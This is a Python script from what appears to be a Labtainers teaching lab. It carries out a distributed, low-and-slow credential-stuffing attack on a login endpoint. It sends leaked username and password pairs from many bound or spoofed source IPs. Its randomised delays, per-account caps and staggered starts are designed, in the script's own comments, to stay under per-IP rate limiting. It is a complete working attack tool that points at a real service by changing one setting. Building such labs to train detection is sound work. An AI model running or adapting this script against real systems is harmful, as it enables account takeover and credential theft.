"""
attacker.py - distributed credential-stuffing attack (Labtainers port, stdlib).

Same attack shape as the standalone version (low-and-slow by default:
jittered per-IP timing, per-account cap per IP, staggered starts, a fraction
of real leaked creds mixed in). Two things changed for the lab:

  * No `requests` dependency - plain http.client.
  * Sources are REAL. In the Labtainer the attacker container owns 15 real
    addresses (172.20.0.10..24, added in student_startup.sh) and binds each
    request's socket to one of them, so the distribution is genuine at L3.
    Set via env: TARGET_HOST, TARGET_PORT, SRC_IPS (comma list), BIND_SOURCE=1.
    Standalone (no env) it falls back to faking sources via X-Forwarded-For.
"""

import http.client
import json
import os
import random
import sys
import threading
import time

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CREDENTIALS_FILE = os.path.join(BASE_DIR, "credentials.json")
ACCOUNTS_FILE = os.path.join(BASE_DIR, "accounts.json")

TARGET_HOST = os.environ.get("TARGET_HOST", "127.0.0.1")
TARGET_PORT = int(os.environ.get("TARGET_PORT", "5000"))
BIND_SOURCE = os.environ.get("BIND_SOURCE", "0") == "1"

def _pint(token, default):
    """int(token) if numeric else default -- lets parameter.config tokens
    (replaced per student) coexist with standalone runs (token still literal)."""
    return int(token) if token.isdigit() else default


# --- attack shape knobs: "low and slow" ---
# The *PARAM tokens are replaced per student by parameter.config (RAND_REPLACE),
# so the attack shape and the takeable-account set differ per instance; ranges
# are chosen so the attack always stays detectable (account fan-out >= 4).
NUM_SIMULATED_IPS = 15                              # unused when SRC_IPS is set
ATTEMPTS_PER_IP = _pint("ATTEMPTSPARAM", 15)
DELAY_MEAN = float(_pint("DELAYPARAM", 8))
DELAY_JITTER = 2.0
MAX_ATTEMPTS_PER_ACCOUNT_PER_IP = _pint("CAPPARAM", 2)
ORDERING = "shuffled"
OVERLAP_FRACTION = _pint("OVERLAPPARAM", 50) / 100.0  # fraction of leaked pairs
                          # actually valid here (which accounts are takeable)
START_SPREAD = float(_pint("SPREADPARAM", 60))     # staggered IP starts, kept
                          # below the detector's account window

# --- alt "loud" sanity-check config (naive_ip catches some of this) ---
# NUM_SIMULATED_IPS = 15; ATTEMPTS_PER_IP = 40
# DELAY_MEAN = 0.05; DELAY_JITTER = 0.0
# MAX_ATTEMPTS_PER_ACCOUNT_PER_IP = 5; START_SPREAD = 0.0


def source_ips():
    """Real source IPs to send from. Lab sets SRC_IPS; standalone fakes them."""
    env = os.environ.get("SRC_IPS", "").strip()
    if env:
        return [ip.strip() for ip in env.split(",") if ip.strip()]
    return ["10.0.0.{}".format(n + 1) for n in range(NUM_SIMULATED_IPS)]


def post_login(src_ip, username, password):
    """One /login POST, sourced from src_ip. Returns HTTP status or None."""
    headers = {"Content-Type": "application/json", "X-Sim-Source": "attacker"}
    if BIND_SOURCE:
        conn = http.client.HTTPConnection(
            TARGET_HOST, TARGET_PORT, timeout=2, source_address=(src_ip, 0)
        )
    else:
        conn = http.client.HTTPConnection(TARGET_HOST, TARGET_PORT, timeout=2)
        headers["X-Forwarded-For"] = src_ip
    try:
        body = json.dumps({"username": username, "password": password})
        conn.request("POST", "/login", body=body, headers=headers)
        resp = conn.getresponse()
        resp.read()
        return resp.status
    except OSError as e:
        print("[attacker] request failed from {}: {}".format(src_ip, e))
        return None
    finally:
        conn.close()


def load_credentials():
    if not os.path.exists(CREDENTIALS_FILE):
        sys.exit("[attacker] missing {}".format(CREDENTIALS_FILE))
    with open(CREDENTIALS_FILE, "r") as f:
        data = json.load(f)
    pairs = [(e["username"], e["password"]) for e in data.get("credentials", [])]
    if not pairs:
        sys.exit("[attacker] {} has no credentials to stuff".format(CREDENTIALS_FILE))
    return pairs


def load_real_accounts():
    if not os.path.exists(ACCOUNTS_FILE):
        return []
    with open(ACCOUNTS_FILE, "r") as f:
        data = json.load(f)
    return [(e["username"], e["password"]) for e in data.get("accounts", [])]


def apply_overlap(pairs, real_accounts, fraction):
    if not real_accounts or fraction <= 0:
        return pairs
    pairs = list(pairs)
    n_real = int(len(pairs) * fraction)
    real_sample = random.sample(real_accounts, min(n_real, len(real_accounts)))
    pairs[:len(real_sample)] = real_sample
    random.shuffle(pairs)
    return pairs


def build_attempt_sequence(pairs, ordering, cap_per_account, n_attempts):
    counts = {}
    sequence = []
    pool = list(pairs)
    if ordering == "round_robin":
        idx = 0
        guard = 0
        while len(sequence) < n_attempts and guard < n_attempts * 20:
            guard += 1
            username, password = pool[idx % len(pool)]
            idx += 1
            if counts.get(username, 0) >= cap_per_account:
                continue
            counts[username] = counts.get(username, 0) + 1
            sequence.append((username, password))
    else:
        random.shuffle(pool)
        guard = 0
        while len(sequence) < n_attempts and guard < n_attempts * 20:
            guard += 1
            username, password = random.choice(pool)
            if counts.get(username, 0) >= cap_per_account:
                continue
            counts[username] = counts.get(username, 0) + 1
            sequence.append((username, password))
    return sequence


def run_attack():
    pairs = load_credentials()
    real_accounts = load_real_accounts()
    pairs = apply_overlap(pairs, real_accounts, OVERLAP_FRACTION)
    ips = source_ips()
    print("[attacker] target {}:{}, bind_source={}".format(TARGET_HOST, TARGET_PORT, BIND_SOURCE))
    print(("[attacker] {} credential pairs across {} source IPs " "(overlap_fraction={})").format(len(pairs), len(ips), OVERLAP_FRACTION))

    ip_plans = []
    for ip in ips:
        sequence = build_attempt_sequence(
            pairs, ORDERING, MAX_ATTEMPTS_PER_ACCOUNT_PER_IP, ATTEMPTS_PER_IP
        )
        start_offset = random.uniform(0, START_SPREAD)
        ip_plans.append((ip, sequence, start_offset))

    ip_plans.sort(key=lambda p: p[2])

    # Distributed attack: every source IP runs CONCURRENTLY, each in its own
    # thread, with a staggered start within START_SPREAD. This is what makes it
    # a genuine *distributed* campaign -- many sources converge on each targeted
    # account within the same detection window (high per-account source
    # fan-out), while each individual source stays slow enough (jittered
    # per-attempt delay) to stay under per-IP rate limiting. Running the sources
    # sequentially instead would stretch the campaign over the sum of all their
    # durations, smearing each account's fan-out across time so no single window
    # ever accumulates it -- which defeats account_aware detection.
    t0 = time.time()
    threads = []
    for ip, sequence, start_offset in ip_plans:
        th = threading.Thread(target=run_one_ip, args=(ip, sequence, start_offset, t0))
        th.daemon = True
        threads.append(th)
        th.start()
    for th in threads:
        th.join()
    print("[attacker] done")


def run_one_ip(ip, sequence, start_offset, t0):
    """One source IP's slice of the campaign (runs in its own thread)."""
    wait = (t0 + start_offset) - time.time()
    if wait > 0:
        time.sleep(wait)
    print("[attacker] IP {} starting ({} attempts planned)".format(ip, len(sequence)))
    for username, password in sequence:
        status = post_login(ip, username, password)
        if status == 429:
            print("[attacker] IP {} got blocked (429) - moving on".format(ip))
            break
        time.sleep(max(0.0, random.gauss(DELAY_MEAN, DELAY_JITTER)))


if __name__ == "__main__":
    run_attack()
